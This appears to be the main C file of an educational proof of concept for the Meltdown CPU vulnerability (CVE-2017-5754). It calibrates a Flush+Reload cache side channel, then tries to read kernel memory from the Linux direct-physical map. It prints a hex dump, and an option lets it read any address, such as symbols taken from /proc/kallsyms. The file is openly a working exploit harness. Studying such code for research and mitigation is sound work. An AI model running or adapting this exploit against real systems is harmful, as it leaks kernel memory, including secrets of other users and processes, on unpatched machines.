/*
 * main.c — Meltdown v0 Demonstration
 *
 * CK: three demonstrations in one binary:
 *
 *   [1] Flush+Reload self-test (--selftest-only):
 *       pure user-space. no kernel addresses. just proves the side channel
 *       primitive is calibrated correctly on this machine. always run this first.
 *
 *   [2] Full Meltdown attack (default):
 *       attempts to read from the Linux kernel's direct-physical map at
 *       0xffff880000000000. if the system is vulnerable (no KPTI), you'll
 *       see actual physical memory content in the hex dump. if patched,
 *       you'll see all 0xFF (unknown bytes) and a "not vulnerable" message.
 *
 *   [3] Custom address read (--addr 0x<hex> --len <bytes>):
 *       read from any virtual address. useful for reading a known kernel
 *       symbol once you have its address from /proc/kallsyms.
 *
 * usage:
 *   ./meltdown                           # run selftest + default demo
 *   ./meltdown --selftest-only           # only run the side channel test
 *   ./meltdown --addr 0xffff880000000000 --len 128   # read specific address
 *
 * IMPORTANT: this must run as root OR with proper capabilities on modern
 * Linux, because reading /proc/kallsyms for kernel addresses requires
 * kptr_restrict to be 0. the Meltdown attack itself needs no special
 * privileges — that's the whole point of the vulnerability.
 */

#include "meltdown.h"
#include "flush_reload.h"

#include <stdio.h>
#include <stdint.h>
#include <stdlib.h>
#include <string.h>
#include <time.h>
#include <inttypes.h>

/* =========================================================================
 * Output helpers
 * ========================================================================= */

/*
 * print a hex dump matching the paper's Listing 3/4 format:
 *   address: xx xx xx xx xx xx xx xx  xx xx xx xx xx xx xx xx  |ASCII...|
 *
 * CK: unknown bytes (0xFF in our encoding) print as "XX" — exactly like
 * the paper does for bytes the side channel couldn't read.
 */
static void hexdump(uint64_t addr, const uint8_t *data, size_t len)
{
    size_t i;
    for (i = 0; i < len; i += 16) {
        size_t j;

        /* address column */
        printf("%08" PRIx64 ": ", addr + i);

        /* hex bytes */
        for (j = 0; j < 16 && (i + j) < len; j++) {
            if (data[i + j] == 0xFF) {
                printf("XX ");    /* paper's notation for unreadable bytes */
            } else {
                printf("%02x ", data[i + j]);
            }
        }
        /* padding for short last row */
        for (; j < 16; j++) {
            printf("   ");
        }

        /* ASCII column */
        printf("|");
        for (j = 0; j < 16 && (i + j) < len; j++) {
            uint8_t c = data[i + j];
            /* printable ASCII that isn't our sentinel value */
            printf("%c", (c >= 0x20 && c < 0x7f && c != 0xFF) ? (char)c : '.');
        }
        printf("|\n");
    }
}

/* =========================================================================
 * Demonstration routines
 * ========================================================================= */

/*
 * [1] Flush+Reload self-test
 *
 * CK: the very first thing to run on any new machine. if this fails,
 * nothing else will work because the measurement primitive is broken.
 * common causes: CACHE_HIT_THRESHOLD wrong for this CPU, or running
 * in a VM with VMEXIT overhead blowing up our timing measurements.
 */
static void run_selftest(uint8_t *probe_array)
{
    printf("=== [1] Flush+Reload Self-Test ===\n");
    printf("    testing the side channel primitive with known user-space values\n");
    printf("    (no kernel addresses involved, this is pure user-space)\n\n");

    if (selftest_flush_reload(probe_array)) {
        printf("    [PASS] side channel works correctly on this machine\n");
        printf("           current CACHE_HIT_THRESHOLD = %d cycles\n",
               CACHE_HIT_THRESHOLD);
        printf("           if you want to tune this, see flush_reload.h\n");
    } else {
        printf("    [FAIL] side channel measurement is not working\n");
        printf("           adjust CACHE_HIT_THRESHOLD in flush_reload.h:\n");
        printf("             - increase it if you're getting too many misses\n");
        printf("             - decrease it if you're getting false positives\n");
        printf("           also check if you're in a VM (VMEXITs add latency)\n");
    }
    printf("\n");
}

/*
 * CK: the direct-physical map base address.
 *
 * on Linux x86-64 without KASLR: physical address 0x0 maps to kernel virtual
 * address 0xffff880000000000. this means reading from this virtual address
 * with Meltdown is equivalent to reading physical RAM starting at byte 0.
 * that physical RAM contains whatever the OS loaded there — often the first
 * page of the kernel itself.
 *
 * with KASLR (Linux >= 4.12): the direct-physical map is randomized with
 * 40-bit entropy. but as paper Section 5.2 explains, with 8GB of RAM you
 * only need 128 probes to find it (test in 8GB steps). we don't implement
 * KASLR derandomization in v0 — that's an extension.
 *
 * with KPTI (kernel >= 4.15, all patched systems): the kernel is completely
 * unmapped from the user-space page tables. there's no valid virtual address
 * to try. Meltdown simply doesn't work.
 */
#define LINUX_DIRECT_MAP_BASE   0xffff880000000000ULL
#define DEFAULT_DUMP_BYTES      128

/*
 * [2] Full Meltdown attack demonstration
 *
 * CK: we attempt to read DEFAULT_DUMP_BYTES bytes from the kernel's
 * direct-physical map. we time it and print a report showing:
 *   - success rate (% of bytes actually read vs returned as XX)
 *   - effective read speed in KB/s
 *   - hex dump of what we got
 *
 * the paper achieved 503 KB/s on i7-8700K with TSX exception suppression.
 * our v0 uses exception handling (SIGSEGV + siglongjmp) which is slower
 * due to the kernel trap overhead per byte. that's one of the paper's
 * explicit optimizations we haven't added yet.
 */
static void run_meltdown_demo(uint8_t *probe_array,
                               uint64_t target_addr,
                               size_t   nbytes)
{
    uint8_t *output;
    size_t successful;
    struct timespec t_start, t_end;
    double elapsed, rate;

    printf("=== [2] Meltdown Attack Demo ===\n");
    printf("    target: 0x%016" PRIx64 "\n", target_addr);
    printf("    bytes:  %zu\n", nbytes);
    printf("    method: exception handling via SIGSEGV + sigsetjmp/siglongjmp\n\n");

    output = (uint8_t *)malloc(nbytes);
    if (!output) {
        fprintf(stderr, "    malloc failed\n");
        return;
    }
    memset(output, 0xFF, nbytes);

    printf("    reading...\n");
    clock_gettime(CLOCK_MONOTONIC, &t_start);

    successful = meltdown_read_buffer(target_addr, output, nbytes, probe_array);

    clock_gettime(CLOCK_MONOTONIC, &t_end);

    elapsed = (double)(t_end.tv_sec  - t_start.tv_sec)
            + (double)(t_end.tv_nsec - t_start.tv_nsec) / 1e9;

    printf("\n    result: %zu/%zu bytes successfully read (%.1f%%) in %.2fs\n",
           successful, nbytes,
           (double)successful / (double)nbytes * 100.0,
           elapsed);

    if (successful > 0 && elapsed > 0.0) {
        rate = (double)successful / elapsed / 1024.0;
        printf("    rate:   %.2f KB/s  (paper achieves up to 503 KB/s with TSX)\n",
               rate);
    }

    printf("\n");

    if (successful > 0) {
        printf("    *** VULNERABLE — kernel memory leaked ***\n\n");
        printf("    memory dump (XX = byte not readable, see paper Listing 3/4 format):\n\n");
        hexdump(target_addr, output, nbytes);
    } else {
        printf("    *** NOT VULNERABLE — all bytes returned 0xFF ***\n\n");
        printf("    possible reasons:\n");
        printf("      (a) KPTI/KAISER is active — kernel not mapped in user page tables\n");
        printf("          check: cat /boot/config-$(uname -r) | grep PGTABLE_ISOLATION\n");
        printf("          check: dmesg | grep 'page table isolation'\n");
        printf("      (b) hardware mitigation — newer Intel CPUs have in-silicon fixes\n");
        printf("          check: grep . /sys/devices/system/cpu/vulnerabilities/meltdown\n");
        printf("      (c) AMD CPU — AMD is not generally vulnerable (paper Section 6.3)\n");
        printf("      (d) wrong target address — KASLR may have moved the direct-map\n");
        printf("          check: sudo grep 'page_offset_base' /proc/kallsyms\n");
    }

    printf("\n");
    free(output);
}

/* =========================================================================
 * argument parsing helpers
 * ========================================================================= */

static void usage(const char *prog)
{
    printf("usage:\n");
    printf("  %s                           run selftest + default demo\n", prog);
    printf("  %s --selftest-only           only test the side channel\n", prog);
    printf("  %s --addr 0x<hex>            read from specific address\n", prog);
    printf("  %s --addr 0x<hex> --len N    read N bytes from address\n", prog);
    printf("\nexamples:\n");
    printf("  %s --addr 0xffff880000000000 --len 256\n", prog);
    printf("  %s --selftest-only\n", prog);
}

/* =========================================================================
 * main
 * ========================================================================= */

int main(int argc, char *argv[])
{
    uint8_t  *probe_array;
    int       selftest_only = 0;
    uint64_t  target_addr   = LINUX_DIRECT_MAP_BASE;
    size_t    nbytes        = DEFAULT_DUMP_BYTES;
    int       i;

    printf("Meltdown v0 — Educational Implementation\n");
    printf("Based on: Lipp et al., \"Meltdown: Reading Kernel Memory\n");
    printf("          from User Space\", USENIX Security 2018\n");
    printf("CVE: CVE-2017-5754\n");
    printf("=========================================================\n\n");

    /* parse arguments */
    for (i = 1; i < argc; i++) {
        if (strcmp(argv[i], "--selftest-only") == 0) {
            selftest_only = 1;
        } else if (strcmp(argv[i], "--addr") == 0 && i + 1 < argc) {
            target_addr = (uint64_t)strtoull(argv[++i], NULL, 16);
        } else if (strcmp(argv[i], "--len") == 0 && i + 1 < argc) {
            nbytes = (size_t)strtoull(argv[++i], NULL, 10);
        } else if (strcmp(argv[i], "--help") == 0 ||
                   strcmp(argv[i], "-h") == 0) {
            usage(argv[0]);
            return 0;
        } else {
            fprintf(stderr, "unknown argument: %s\n", argv[i]);
            usage(argv[0]);
            return 1;
        }
    }

    /* seed rand() for probe array scan order shuffle */
    srand((unsigned int)time(NULL));

    /*
     * CK: initialize — allocate probe array + install SIGSEGV handler.
     * this must happen before anything else. if mmap fails (out of memory)
     * or sigaction fails (very unusual), we can't proceed.
     */
    probe_array = meltdown_init();
    if (!probe_array) {
        fprintf(stderr, "initialization failed (mmap or sigaction error)\n");
        return 1;
    }

    /* always run self-test first */
    run_selftest(probe_array);

    /* run the attack demo unless explicitly skipped */
    if (!selftest_only) {
        run_meltdown_demo(probe_array, target_addr, nbytes);
    }

    meltdown_cleanup(probe_array);
    return 0;
}
